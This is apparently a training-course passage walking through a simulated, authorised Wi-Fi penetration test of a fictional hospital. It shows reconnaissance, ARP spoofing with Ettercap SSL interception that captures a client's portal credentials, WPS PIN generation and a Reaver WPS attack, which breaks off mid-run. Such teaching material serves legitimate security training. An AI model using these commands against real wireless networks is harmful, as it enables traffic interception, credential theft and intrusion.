<!-- htb-academy-module: 305 -->

# Intro to Attacking Corporate Wi-Fi Networks

---


You've done it! Congratulations, you've reached the end of the `Wi-Fi Penetration Tester` job role path! You have been exposed to key modern tools and methodologies for enumerating and attacking real-world wireless networks. Corporate wireless networks are often well-hardened, but this path has provided knowledge that will make you a better wireless assessor and enable you to provide clients with the best possible 360-degree review of their wireless implementations.

This path was designed to present realistic, modern wireless attack paths in a series of hands-on labs without requiring external hardware. Many of these attacks are difficult to practice without direct experience conducting enterprise wireless network assessments.

Until now, the modules in this path have demonstrated wireless attacks in isolation. This module will take us step-by-step through an `simulated` Wi-Fi penetration test against a fictional global hospital called `StarLight` Hospitals. While the goal of the lab is to compromise all Wi-Fi networks and obtain access to sensitive data in the hospital domain, this will not just be a walkthrough of how to solve the lab. The guided portion of the module will detail the thought process of an experienced pentester working through a network, chasing down every lead and leaving no stone unturned in the process. We will dig through enumeration data and attempt tactics that will fail to gain us further access in the network until we ultimately uncover the tactics that work to move progress forward. This module will simulate a realistic scenario of attacking enterprise wireless network to obtain a foothold in an Active Directory environment, perform further enumeration and attacks, and ultimately compromise the target domain. This module aims to show that penetration testers and red teamers should not overlook wireless attacks, and sometimes even modern wireless implementations are not put together well, leaving open holes that attackers can exploit. 

Our goal was to keep the path as hands-on as possible, providing multiple realistic wireless labs to hone your skills. This module lab will require you to call on all of the skills learned in this path, so I hope you kept good notes!

---

## Getting the Most Out of this Module

It is recommended to take the module twice, once from a `black-box` perspective, approaching this as an actual Wi-Fi penetration test and taking detailed notes of the activities performed, the identified weaknesses, and the attack path to the in-scope domains. The sections will serve as a guide to complete the assessment; however, being able to complete the assessment without assistance is an excellent gauge of readiness for the certification exam.

In the next section, we will cover the scenario and scope of this mock engagement and get things started. Now, let's go through the engagement letter/scope so we can kick off this assessment.


# Scenario & Kickoff

---

## Scenario

We are a penetration tester for `Cyber Allstars, Ltd.`. Our customer, `StarLight Hospitals`, has experienced rapid growth over the past few years, opening multiple satellite clinics in addition to the main hospital/corporate headquarters office. They have undergone standard compliance penetration tests over the past five years. Still, following a recent breach, the board of directors has brought on an extremely tech-savvy new CISO who aims to rebuild its security program, beginning with various types of security assessments.

We have been assigned to the wireless portion of the first extensive assessment, with attack boxes placed at two of their satellite facilities and the corporate office at the main hospital site.

The satellite clinics follow one of two possible SSID groupings, which are mirrored across similar facilities. Therefore, the CISO would like to assess two key facilities and then apply any remediations across those with the same setup.

They provided the following in-scope SSIDs:

| Clinic 1          | Clinic 2        | Corporate HQ     |
|-------------------|------------------|------------------|
| StarLight-Guest   | StarLight-BYOD   | StarLight-ENT    |
| StarLight-WCD     | StarLight-SEC    |                  |
| StarLight-PRT     |                  |                  |
| StarLight-INT     |                  |                  |

`StarLight-Guest` uses a captive portal at `https://captive.starlight.local`, where guest users must log in with their credentials before gaining internet access.

Automated testing techniques, such as enumeration and vulnerability scanning are permitted; however, we must work carefully to avoid causing any service disruptions. The following are out of scope for this assessment:

- `Physical attacks against StarLight Hospitals facilities`
- `Destructive actions or Denial of Service (DoS) testing`
- `Modifications to the environment without written consent from authorized StarLight Hospitals IT staff`

Our assignment is to connect to the attack boxes deployed in each office and assess the security of all in-scope SSIDs. If we can bypass security measures and gain access to the Corporate HQ (StarLight-ENT) SSID, the CISO would like to see if we can pivot to the internal corporate LAN and, if so, how far we can go.

---

## Project Kickoff

We've already had the project kickoff call with the customer, have a signed Scope of Work (SoW) that lists the specifics of testing, such as the methodology, timeline, agreed-upon meetings, and deliverables. The client also signed a Rules of Engagement (RoE) document, which we've checked against the scope listed above.

The engagement window is five days of testing, followed by two additional days for reporting. The testing window is wide open (24/7), so we can perform attacks at any time of the day, which can be critical for certain wireless attacks to ensure clients are connected.

To maximize testing and ensure flexibility, the client has deployed one of our custom wireless attack boxes at each location. Now, that all the admin tasks are out of the way let's connect to the attack box at `Clinic 1` and get started!


# Initial Reconnaissance

---

We've been given the in‑scope SSIDs for `Clinic‑1`: StarLight-Guest, StarLight-WCD, StarLight-PRT, and StarLight-INT. Let's begin reconnaissance and scanning for those networks. Reconnaissance is a critical phase of a Wi‑Fi pentest because it tells us which authentication methods the APs are using and helps us choose the most effective attack paths early on. We will limit our testing to these authorized SSIDs only as it is not acceptable to perform reconnaissance on networks we're not authorized to assess.

---

### StarLight-Guest

First, let’s change the mode of our `wlan0` interface into monitor mode using `airmon-ng`.

```shell
airmon-ng start wlan0

Found 4 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
    183 avahi-daemon
    197 wpa_supplicant
    200 avahi-daemon
    211 NetworkManager

PHY	Interface	Driver		Chipset

phy1	wlan0		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
		(mac80211 monitor mode vif enabled for [phy1]wlan0 on [phy1]wlan0mon)
		(mac80211 station mode vif disabled for [phy1]wlan0)
phy2	wlan1		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
```

Once our interface is in monitor mode, we'll use `airodump-ng` to start scanning and see which Wi-Fi networks are around us. This will give us a list of SSIDs, BSSIDs, channels, and connected clients that we can use for our recon.


```shell
airodump-ng wlan0mon

 CH  5 ][ Elapsed: 6 s ][ 2025-09-26 23:44 

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 A6:73:8D:41:87:F9  -28        5        0    0   6   54   WPA2 CCMP   PSK  Motorola                
 D8:D6:3D:EB:29:D5  -28        5        0    0   6   54   WPA2 CCMP   PSK  StarLight-WCD           
 4A:03:5F:1F:D4:90  -28        5        0    0   6   54   WPA2 CCMP   PSK  thomas                  
 C6:ED:56:29:39:A8  -28        5        0    0   6   54   WPA2 CCMP   PSK  MelitaWiFi              
 82:8D:D6:00:5C:E6  -28        5        0    0   6   54   WPA2 CCMP   PSK  T-Com Hotspot           
 F6:87:94:5B:6C:90  -28        5        0    0   6   54   OPN              Free Internet Access    
 DE:8E:0C:B1:AB:73  -28        5        0    0   6   54   OPN              Telstra AIR             
 A6:23:12:84:37:0F  -28        5        0    0  11   54   WPA2 CCMP   PSK  YQB-Internet            
 96:9D:11:57:3D:9C  -28        7        0    0   5   54   OPN              ZurichAirport           
 26:CE:75:A9:17:36  -28        7        0    0   4   54   WPA2 CCMP   PSK  Hilton Honors           
 C6:36:77:57:E6:7F  -28        7        0    0   3   54   WPA2 CCMP   PSK  BTFON                   
 D8:D6:3D:EB:29:D6  -28        7        0    0   3   54   WPA2 CCMP   PSK  StarLight-WCD           
 16:21:8C:99:91:E4  -28        7        0    0   3   54   WPA2 CCMP   PSK  TWCWiFi                 
 9A:B6:C6:C6:30:F3  -28        7        0    0   3   54   WPA2 CCMP   PSK  docomo                  
 0E:23:3F:42:38:69  -28        7        0    0   3   54   WPA2 CCMP   PSK  swisscom                
 EE:53:43:D4:AD:15  -28        7        0    0   3   54   WPA2 CCMP   PSK  xerox                   
 1A:DA:7B:50:A5:DE  -28        6        0    0   2   54   WPA2 CCMP   PSK  ENTEL-SCZ
```

As seen in the output above, running `airodump-ng` without filters shows many SSIDs, most of which aren't in our scope. That's typical in real Wi-Fi engagements as well: we often see far more networks than the few we actually need to test. To focus only on an in-scope network (for example, `StarLight-Guest`), let's filter the scan with the `--essid` option:



```shell
airodump-ng wlan0mon --essid StarLight-Guest

 CH 14 ][ Elapsed: 0 s ][ 2025-10-03 20:20 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 52:CD:8C:79:AD:87  -47 100      253        0    0   1   54   OPN              StarLight-Guest                              

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes
                                  
 (not associated)   0E:DA:A6:8B:64:C9  -49    0 - 1      0       12         StarLight-INT                                    
 52:CD:8C:79:AD:87  2A:B6:1A:63:7A:BC  -29    0 - 1      0        1         StarLight-Guest 
```

With the `--essid` option, we now only see our in-scope target, `StarLight-Guest`. From the output above, we can also see that one client is currently connected to the Guest network and another client is actively probing for `StarLight-INT`. Let's note those observations and move on to the next step.

---

### StarLight-WCD

Next, let's scan for our next in-scope target, `StarLight-WCD`, using `airodump-ng`.


```shell
airodump-ng wlan0mon --essid StarLight-WCD


 CH 13 ][ Elapsed: 6 s ][ 2025-09-26 23:47 

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 D8:D6:3D:EB:29:D5  -28        5        0    0   6   54   WPA2 CCMP   PSK  StarLight-WCD           
 D8:D6:3D:EB:29:D6  -28        5        0    0   3   54   WPA2 CCMP   PSK  StarLight-WCD           
 D8:D6:1D:1B:34:D2  -28        5        0    0   2   54   WPA2 CCMP   PSK  StarLight-WCD           
 D8:D6:2D:EB:34:D2  -28        8        0    0   1   54   WPA2 CCMP   PSK  StarLight-WCD           
 D8:D6:3D:EB:39:D1  -28        8        0    0   1   54   WPA2 CCMP   PSK  StarLight-WCD           
 10:7B:EF:08:A3:B4  -28        8        0    0   1   54   WPA2 CCMP   PSK  StarLight-WCD           
 D8:D6:2D:EB:34:D1  -28        8        0    0   1   54   WPA2 CCMP   PSK  StarLight-WCD           
 D8:D6:2D:EB:34:D5  -28        8        0    0   1   54   WPA2 CCMP   PSK  StarLight-WCD           
 D8:D6:1D:EB:34:D2  -28        8        0    0   1   54   WPA2 CCMP   PSK  StarLight-WCD           
 D8:D6:3D:EB:34:D1  -28        8        0    0   1   54   WPA2 CCMP   PSK  StarLight-WCD           
 D8:D6:3D:EB:29:D4  -28        8        0    0   1   54   WPA2 CCMP   PSK  StarLight-WCD
```

From the output, we can see that there are multiple StarLight-WCD access points, all running on `WPA2`. This usually suggests that the network might be operating in an [ad-hoc](https://en.wikipedia.org/wiki/Wireless_ad_hoc_network) style setup. It's actually pretty common to run into this during Wi-Fi engagements, where a single SSID is broadcasted from multiple APs.

Since we've noticed that the AP is running `WPA2`, it's always a good idea to check whether `WPS` is enabled. WPS can often lead to an easy compromise if it's active. Let's enumerate WPS support using `airodump-ng` with the `--wps` option:

```shell
airodump-ng wlan0mon --essid StarLight-WCD --wps

 CH  3 ][ Elapsed: 1 min ][ 2025-10-03 20:37 

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH WPS                ESSID

 D8:D6:3D:EB:29:D5  -28        5        0    0   6   54   WPA2 CCMP   PSK  0.0    StarLight-WCD
 D8:D6:3D:EB:29:D6  -28        5        0    0   3   54   WPA2 CCMP   PSK  0.0    StarLight-WCD
 D8:D6:1D:1B:34:D2  -28        5        0    0   2   54   WPA2 CCMP   PSK  0.0    StarLight-WCD
 D8:D6:3D:EB:39:D1  -28        7        0    0   1   54   WPA2 CCMP   PSK  0.0    StarLight-WCD
 D8:D6:2D:EB:34:D2  -28        7        0    0   1   54   WPA2 CCMP   PSK  0.0    StarLight-WCD
 D8:D6:1D:EB:34:D2  -28        7        0    0   1   54   WPA2 CCMP   PSK  0.0    StarLight-WCD
 10:7B:EF:08:A3:B4  -28        7        0    0   1   54   WPA2 CCMP   PSK  2.0    StarLight-WCD
 D8:D6:2D:EB:34:D1  -28        7        0    0   1   54   WPA2 CCMP   PSK  0.0    StarLight-WCD
 D8:D6:2D:EB:34:D5  -28        7        0    0   1   54   WPA2 CCMP   PSK  0.0    StarLight-WCD
 D8:D6:3D:EB:29:D4  -28        7        0    0   1   54   WPA2 CCMP   PSK  0.0    StarLight-WCD
 D8:D6:3D:EB:34:D1  -28        7        0    0   1   54   WPA2 CCMP   PSK  0.0    StarLight-WCD 
```

From the output above, we can see that the AP with the BSSID `10:7B:EF:08:A3:B4` has WPS enabled. We can further narrow our capture to that specific AP using the `--bssid` and `-c` options so that we only see traffic on its channel and from that BSSID. 


```shell
airodump-ng wlan0mon --essid StarLight-WCD --wps -c 1 --bssid 10:7B:EF:08:A3:B4

 CH  1 ][ Elapsed: 6 s ][ 2025-10-03 20:39 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH WPS                ESSID

 10:7B:EF:08:A3:B4  -28 100       98        0    0   1   54   WPA2 CCMP   PSK  2.0 LAB,DISP,KPAD  StarLight-WCD 

```

This focused capture makes it easier to inspect the AP's advertised options (including WPS details) and any connected clients. We can see the AP is advertising multiple WPS options, such as `LAB`, `DISP`, and `KPAD`. The PBC option is not visible, if we had physical access to the AP and pressed its WPS button, PBC would be enabled and would appear in the airodump-ng output. With PBC enabled, we could directly connect and obtain the PSK, as shown in the `Attacking Wi-Fi Protected Setup (WPS)` module. Since PBC is not enabled here, let's record these findings for reconnaissance and move on.


---


### StarLight-PRT

Now let's scan our next target, `StarLight-PRT`, using `airodump-ng`.


```shell
airodump-ng wlan0mon --essid StarLight-PRT

 CH  4 ][ Elapsed: 0 s ][ 2025-09-26 23:50 

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 9C:9A:03:39:BD:7A  -28        2        0    0   1   54   WPA3 CCMP   SAE  StarLight-PRT           
 9C:9A:02:35:BD:7B  -28        2        0    0   1   54   WPA3 CCMP   SAE  StarLight-PRT           
 9C:9A:01:34:BD:7B  -28        2        0    0   1   54   WPA3 CCMP   SAE  StarLight-PRT 

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 (not associated)   02:30:82:38:44:C3  -49    0 - 1     18        6         StarLight-INT
 9C:9A:03:39:BD:7A  F2:7B:12:97:B2:E8  -29    0 -54      0        1
```

From the output above, we can see multiple APs advertising the same SSID (likely an ad-hoc-style deployment) and using `WPA3`. Since it's WPA3, let's check whether it's running in `WPA3‑SAE` (solo) or `WPA2/WPA3` (transition) mode.


To do that, we'll save the packet capture of airodump-ng using the `-w` option followed by filename to save and inspect it in Wireshark:


```shell
airodump-ng wlan0mon --essid StarLight-PRT -w StarLight-PRT
21:07:28  Created capture file "StarLight-PRT-01.cap".

 CH  5 ][ Elapsed: 1 min ][ 2025-10-03 21:08 

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 9C:9A:03:39:BD:7A  -28       45        0    0  11   54   WPA3 CCMP   SAE  StarLight-PRT                                       
 9C:9A:01:34:BD:7B  -28       49        0    0   1   54   WPA3 CCMP   SAE  StarLight-PRT                                       
 9C:9A:02:35:BD:7B  -28       49        0    0   1   54   WPA3 CCMP   SAE  StarLight-PRT                                       
```

We proceed to open the resulting packet capture file (`StarLight-PRT-01.cap`) in Wireshark, find a `Beacon frame` for the AP, and check the `RSN Information` → `AKM List`.

Looking at the first beacon frame of the AP, we can see it only supports `SAE`, which means it's running in `WPA3‑SAE` (solo) mode.

![Wireshark capture showing 802.11 Beacon frame for SSID "StarLight-PRT" with RSN information; Auth Key Management is SAE (SHA256).](images/module-305-002.png)

However, if we inspect the AP that already has a connected client, it shows both WPA2 (PSK) and WPA3 (SAE). This tells us it’s running in transition mode, allowing both WPA2 and WPA3 clients to connect.

![Wireshark capture showing 802.11 Beacon frame for SSID "StarLight-PRT" with RSN information; Auth Key Management supports PSK and SAE (SHA256).](images/module-305-001.png)

Since the AP advertises both WPA2 (PSK) and WPA3 (SAE), we can attempt a downgrade attack against a connected client to capture a WPA handshake and try to crack it offline. If that fails, we can fall back to online brute‑force attempts directly against the AP, but that should be a last resort. Offline attacks are preferable: they make less noise, don’t stress the client or AP, and are generally safer during an engagement. Let’s record these findings for reconnaissance and move on.


---

### StarLight-INT 

Let’s scan our last in‑scope target, StarLight-INT.


```shell
sudo airodump-ng wlan0mon --essid "StarLight-INT" -w StarLight-INT
21:07:28  Created capture file "StarLight-INT-01.cap"

 CH 10 ][ Elapsed: 6 s ][ 2025-10-03 21:23 

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID


 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 (not associated)   D6:D2:49:49:D0:B2  -49    0 - 1      0        4         StarLight-INT 
```

From the output above, we don’t see any AP currently broadcasting the `StarLight-INT` ESSID. However, we do observe a client actively probing for that network. This usually means the AP is offline (powered down, rebooting, or otherwise unavailable), but client devices will keep sending probes looking for it.

We can also generate a Common Probe Graph (CPG) to visualize which APs each client is probing for using `airgraph-ng`. This is handy because it shows `client` → `AP` probe relationships even when the AP itself isn’t currently active. We’ll use the `.csv` file produced earlier by airodump-ng to create the PNG probe graph.

```shell
sudo airgraph-ng -i StarLight-INT-01.csv -g CPG -o StarLight-INT_CPG.png
Getting OUI file from http://standards-oui.ieee.org/oui.txt to /usr/local/share/airgraph-ng/
Completed Successfully

**** WARNING Images can be large, up to 12 Feet by 12 Feet****
Creating your Graph using, INT-01.csv and writing to, StarLight-INT_CPG.png
Depending on your system this can take a bit. Please standby......
```

This will produce `StarLight-INT_CPG.png`, a visual map of clients and the networks they probe for - great for spotting roaming behavior and orphaned client activity.

![Network graph showing client 32:08:BC:A5:BD:02 probing for SSID "StarLight-INT"; device type unknown; one probe and one client displayed; generated by Airgraph-ng.](images/module-305-003.png)


Let’s note the probing client and continue. If the AP comes back up later, we’ll be ready to capture its beacon frames.



---

## Using Kismet


An alternative and highly recommended reconnaissance tool to `airodump-ng` is `Kismet`. When dealing with clients' large ad‑hoc networks and lots of surrounding noise from other APs, it’s easy to get overwhelmed and miss important details. A good penetration tester shouldn’t rely on a single tool but should use multiple tools (Kismet, airodump-ng, Wireshark, etc.) to cross‑check the findings during the reconnaissance phase. Kismet excels at parsing complex environments with many ad‑hoc SSIDs and background noise, helping prevent missed data.

First, we ensure the interface is in monitor mode using airmon-ng (if it isn’t already). Then start Kismet, pointing it at the monitor-mode interface:

```shell
kismet -c wlan0mon
INFO: Including sub-config file: /etc/kismet/kismet_httpd.conf
INFO: Including sub-config file: /etc/kismet/kismet_memory.conf
INFO: Including sub-config file: /etc/kismet/kismet_alerts.conf
INFO: Including sub-config file: /etc/kismet/kismet_80211.conf
INFO: Including sub-config file: /etc/kismet/kismet_logging.conf
INFO: Including sub-config file: /etc/kismet/kismet_filter.conf
INFO: Including sub-config file: /etc/kismet/kismet_uav.conf
INFO: Loading config override file '/etc/kismet/kismet_package.conf'
INFO: Optional sub-config file not present: /etc/kismet/kismet_package.conf
INFO: Loading config override file '/etc/kismet/kismet_site.conf'
INFO: Optional sub-config file not present: /etc/kismet/kismet_site.conf
INFO: Local config and cache directory '/root/.kismet/' does not exist; 
      creating it.

KISMET - Point your browser to http://localhost:2501 (or the address of this system) for the Kismet UI
```

Kismet will start its server and open the web UI in the browser at `http://localhost:2501` to view the interface and begin analysis.

As we are logged in as the root user on the attacker VM and want to open Google Chrome to view Kismet’s web UI, we need to start Chrome with the `--no-sandbox` flag.


```shell
sudo google-chrome --no-sandbox
```

When we open Kismet for the first time, we’ll see a `Set Login` page where we can set the initial credentials. 

![Kismet setup screen prompting to set a login with username and password fields; notes config file locations.](images/module-305-009.png)

After configuring the login, Kismet displays a welcome screen and begins scanning. We’ll see multiple APs listed under the `Devices` tab.

![Kismet device list showing multiple Wi-Fi access points, their encryption types, signal strengths, channels, and uptimes; most use WPA2-PSK AES-CCMP, some are open.](images/module-305-008.png)

To inspect how Kismet is capturing traffic, click `Settings` → `Data Sources` → `wlan0mon`. By default, the interface’s channel option is set to `hop`. Kismet hops channels very quickly (about five times per second), so we can gather data from many channels in a short time.

![Kismet data source details for wlan0mon interface, showing device info, status as running, and a grid of selectable Wi-Fi channels.](images/module-305-007.png)

Under the `Devices` tab, if we apply a filter for our in-scope SSID `StarLight-PRT`, we’ll see all APs broadcasting that SSID. We can quickly notice that one of the APs is running in transition mode (supporting both PSK and SAE) and also has a client connected.

![Kismet device list filtered for "StarLight-PRT" Wi-Fi APs, showing WPA3 encryption, strong signal, channel 1, no clients.](images/module-305-006.png)

By clicking on the AP, we can also view more detailed information about the connected client, such as its `MAC address`, `Manufacturer`, and `Last Connected`.

![Kismet device info for Wi-Fi AP "StarLight-PRT" with WPA3 encryption, showing one connected client 36:19:34:89:A7:4C.](images/module-305-005.png)

Under the `SSID` tab, if we apply a filter for `StarLight-INT`, we can see that one client is actively probing for that SSID. However, both the `Responding` and `Advertising` counts are `0`, indicating that the access point is currently unavailable.

![Kismet SSID list showing "StarLight-INT" as an open network with one device probing, none responding or advertising.](images/module-305-004.png)

Notice how fast reconnaissance and scanning are with Kismet compared to airodump-ng. 

<div class="alert alert-primary fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i> During a Wi-Fi penetration test with a large scope, it is possible to encounter a situation where a station (client) was connected to an AP operating in ad-hoc mode, and airodump-ng failed to detect that client. However, Kismet identified it immediately. This is why, in complex or noisy network environments, it’s good practice to use multiple tools such as Kismet, airodump-ng, and Wireshark to cross-verify results and ensure no important data is missed.
</div>
<br>

---

## Moving On

Now that reconnaissance is complete, we can start the attack phase against the in‑scope targets using the data we collected.


# Abusing the Guest Wi-Fi Network

---

We’ve finished reconnaissance, so let’s move on to attacking our first in-scope target, `StarLight-Guest`. Because it’s an open network and we’ve already observed a connected client, we can attempt to associate with the AP and identify potential attack opportunities, such as targeting the connected client directly or performing a man-in-the-middle attack to capture credentials. Since a captive portal is in scope for this Wi-Fi network, we should also test whether it can be abused (e.g., via a rogue AP + captive/hostile portal or ARP Spoofing).

---

### Enumeration

After connecting to `StarLight-Guest`, let’s check the IP address assigned to our `wlan0` interface using `ifconfig`. 

```shell
ifconfig wlan0
wlan0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 200.200.200.62  netmask 255.255.255.0  broadcast 200.200.200.255
        inet6 fe80::1262:e689:338f:1556  prefixlen 64  scopeid 0x20<link>
        ether 02:00:00:00:01:00  txqueuelen 1000  (Ethernet)
        RX packets 229  bytes 243640 (243.6 KB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 1239  bytes 91771 (91.7 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

Since our IP is `200.200.200.62`, we might assume the gateway is `200.200.200.1`, but it’s best to verify this by displaying the routes using the `route -n` command.

```shell
route -n

Kernel IP routing table
Destination     Gateway         Genmask         Flags Metric Ref    Use Iface
0.0.0.0         200.200.200.1   0.0.0.0         UG    100    0        0 wlan0
200.200.200.1   0.0.0.0         255.255.255.0   U     100    0        0 wlan0
```

Visiting the gateway IP (`200.200.200.1`) in a browser redirects us to the captive portal login page.

![Login page at captive.starlight.local, “Not secure” warning, “Welcome Guest” message, user avatar, username and password fields, and green login button.](images/module-305-010.png)


Let’s note it down and proceed to scan the network in order to find IPs of other clients connected to the same AP using `nmap`.

```shell
nmap -v -n -sn 200.200.200.0/24  | awk '/is up/ {print up}; {gsub (/\(|\)/,""); up = $NF}'
200.200.200.1
200.200.200.60
200.200.200.62
```
As shown in the output above, the Nmap scan identified another client on the target AP with the IP `200.200.200.60`. We can now scan that host further to enumerate running services and look for potential vulnerabilities.


```shell
echo "200.200.200.60" > scope
sudo nmap --open -iL scope
Starting Nmap 7.80 ( https://nmap.org ) at 2025-10-04 11:59 UTC
Nmap scan report for 200.200.200.60
Host is up (0.000094s latency).
Not shown: 999 closed ports
PORT   STATE SERVICE
22/tcp open  ssh
MAC Address: 8E:1A:9E:78:50:64 (Unknown)

Nmap done: 1 IP address (1 host up) scanned in 9.56 seconds
```

From the output, we can see the host is running only `SSH` and no other exploitable services. We’ll proceed with an Man-in-the-Middle (MiTM) attack to intercept all traffic from the client.

---

### Performing ARP Spoofing Attack

We can use `Ettercap` to execute an ARP spoofing attack along with an HTTPS security bypass, positioning ourselves as a Man-in-the-Middle (MiTM) between the client and the gateway. Ettercap offers three methods to bypass HTTPS security:

1. `SSL Interception`: The client must accept a self-signed or untrusted certificate.
2. `SSL Stripping`: The `sslstrip` plugin downgrades HTTPS connections to HTTP, removing the encryption.
3. `DNS Spoofing and Redirection`: Redirects the client to a web server controlled by the attacker. However, similar to SSL interception, the client must accept the self-signed or untrusted certificate for this method to work.

We will use `ettercap` to intercept SSL connections. The tool can be launched with its graphical user interface (GUI) for simplicity. Below is an example screenshot of opening Ettercap's UI.

![Applications menu open to Internet submenu, highlighting Ettercap, with Google Chrome and Wireshark also listed.](images/module-305-022.png)


Once `Ettercap` is launched, select the `wlan0` interface, which is being used to connect to the target AP. Then, click on the `check mark` icon at the top to proceed.

![Ettercap setup screen with a robotic spider logo, “Sniffing at startup” enabled, primary interface set to wlan0.](images/module-305-021.png)

After selecting the interface, click on the `Scan for Hosts` button at the top. This will scan the network for available hosts, specifically the clients connected to the `wlan0` access point.

![Ettercap main screen with robotic spider logo, “Scan for hosts” button highlighted, and status log showing monitored ports and sniffing started.](images/module-305-020.png)
![Ettercap interface with progress window showing “Scanning the whole netmask for 255 hosts…” and a progress bar.](images/module-305-019.png)

Once the scan is complete, click on the `Hosts List` option to view the available hosts. Here, we can see two clients connected to the rogue AP on the `wlan0` interface.

![Ettercap main screen with robotic spider logo, “Hosts List” button highlighted, and log showing two hosts added after scanning 255 hosts.](images/module-305-018.png)
![Ettercap hosts list showing two devices: 200.200.200.1 (MAC 52:CD:8C:79:AD:87) and 200.200.200.60 (MAC 8E:1A:9E:78:50:64).](images/module-305-017.png)

Next, to intercept SSL connections, we ensure that the `HTTPS` service is added. To verify this, we click on `SSL Intercept` and confirm that the `HTTPS` service is listed for IPv4. This is usually enabled by default.

![Ettercap host list with MITM menu open; “SSL Intercept” option highlighted. Two hosts listed: 200.200.200.1 and 200.200.200.60.](images/module-305-016.png)
![Ettercap SSL Intercept tab showing redirect for IPv6 ::/0 HTTPS service.](images/module-305-015.png)

Finally, we initiate `ARP poisoning` without specifying a particular target. This ensures that all hosts in the list are selected automatically.

![Ettercap host list with MITM menu open and “ARP poisoning…” option highlighted; two hosts listed.](images/module-305-014.png)
![Ettercap dialog for MITM ARP Poisoning attack with “Sniff remote connections” selected and OK button highlighted.](images/module-305-013.png)

Once `SSL Intercept` is enabled, clients visiting an SSL-secured website will be prompted to accept a self-signed certificate generated by Ettercap. If the client accepts the certificate and enters their credentials, those credentials will be captured in the Ettercap logs. The effectiveness of this technique hinges on the client’s willingness to accept the self-signed certificate when accessing the site.

![Ettercap ARP poisoning victims: Group 1 and Group 2 set to “ANY (all the hosts in the list)”.](images/module-305-012.png)
![Ettercap shows HTTP credentials captured from 200.200.200.1:443—admin username and password submitted to captive.starlight.local.](images/module-305-011.png)

We can use the credentials obtained from the client to log in to the captive portal.


<div class="alert alert-primary fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i> During a Wi‑Fi assessment, we may encounter a `Guest` AP that was open but properly segmented, so clients could not communicate with each other. By using `macchanger` to impersonate a connected client, we may cause MAC-collision events, resulting in service disruption and DoS conditions for that client. This was considered a valid finding and highlights the need for robust wireless IDS to detect rogue actors attempting to spoof clients and provide timely warnings.
</div>
<br>


# Compromising WPA2 Wi-Fi Network

---

Now let’s focus on attacking our second target, `StarLight-WCD`. During reconnaissance, we noted that the APs appear to be deployed in an ad‑hoc style, use WPA2 authentication, and that one AP has WPS enabled.

There are four primary approaches to attacking WPA2 networks:

1. Exploit WPS (if enabled)
2. Capture a WPA handshake and attempt to crack it offline
3. Check for PMKID vulnerability and attempt to crack it offline
4. Perform an Evil Twin attack

If all four approaches fail, we should still check for `PMF`. A successful deauthentication (when PMF is disabled) remains a valid finding, as it can cause a DoS condition and prevent clients from joining the legitimate AP.

Since we have already found an AP with WPS enabled, let’s begin the attack by targeting that WPS vulnerability.

```shell
airodump-ng wlan0mon --essid StarLight-WCD --wps -c 1 --bssid 10:7B:EF:08:A3:B4

 CH  1 ][ Elapsed: 6 s ][ 2025-10-03 20:39 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH WPS                ESSID

 10:7B:EF:08:A3:B4  -28 100       98        0    0   1   54   WPA2 CCMP   PSK  2.0 LAB,DISP,KPAD  StarLight-WCD 

```

In some cases, we can perform a vendor lookup to refine our list of potential WPS PINs. This can be done using the `oui.txt` file included in Linux distributions. The `oui.txt` file contains information about the organizations that own different MAC address prefixes. To perform a vendor lookup, we can use the following `grep` command, specifying the first portion of the target network’s BSSID:

```shell
cat /var/lib/ieee-data/oui.txt | grep 107BEF
107BEF     (base 16)		Zyxel Communications Corporation
```

From the output above, the AP’s vendor is `Zyxel Communications Corporation`. We can also use Kismet to confirm this. 


![Kismet device info for Wi-Fi AP "StarLight-WCD": WPA2-PSK, MAC 10:7B:EF:08:A3:B4, Zyxel, channel 1, 2.412 GHz, no clients.](images/module-305-023.png)


We can check for known default WPS PINs for this vendor (for example, [vendor PIN lists](https://wpspinleri.blogspot.com/p/zyxel.html)), but since our BSSID is not listed there and the AP may enforce a lockout period, it’s better to use `wpspin` to generate candidate WPS PINs.

```shell
wpspin 10:7B:EF:08:A3:B4
Found 1 PIN(s)
PIN        Name
05661961   24-bit PIN
```

`wpspin` produced a candidate PIN for the target AP. Let’s test it with `Reaver` to see if the PIN is valid. Due to a known bug, setting the interface to monitor mode using `airmon-ng` can cause Reaver to malfunction. Therefore, it is recommended to use the `iw` command for this purpose.


```shell
iw dev wlan0 interface add mon0 type monitor
ifconfig mon0 up
sudo reaver -i mon0 -b 10:7B:EF:08:A3:B4 -p 05661961

Reaver v1.6.5 WiFi Protected Setup Attack Tool
Copyright (c) 2011, Tactical Network Solutions, Craig Heffner <cheffner@tacnetsol.com>

[+] Waiting for beacon from 10:7B:EF:08:A3:B4
[+] Received beacon from 10:7B:EF:08:A3:B4
[!] Found packet with bad FCS, skipping...
[+] Associated with 10:7B:EF:08:A3:B4 (ESSID: StarLight-WCD)
[+] Associated with 10:7B:EF:08:A3:B4 (ESSID: StarLight-WCD)
[+] Associated with 10:7B:EF:08:A3:B4 (ESSID: StarLight-WCD)
```

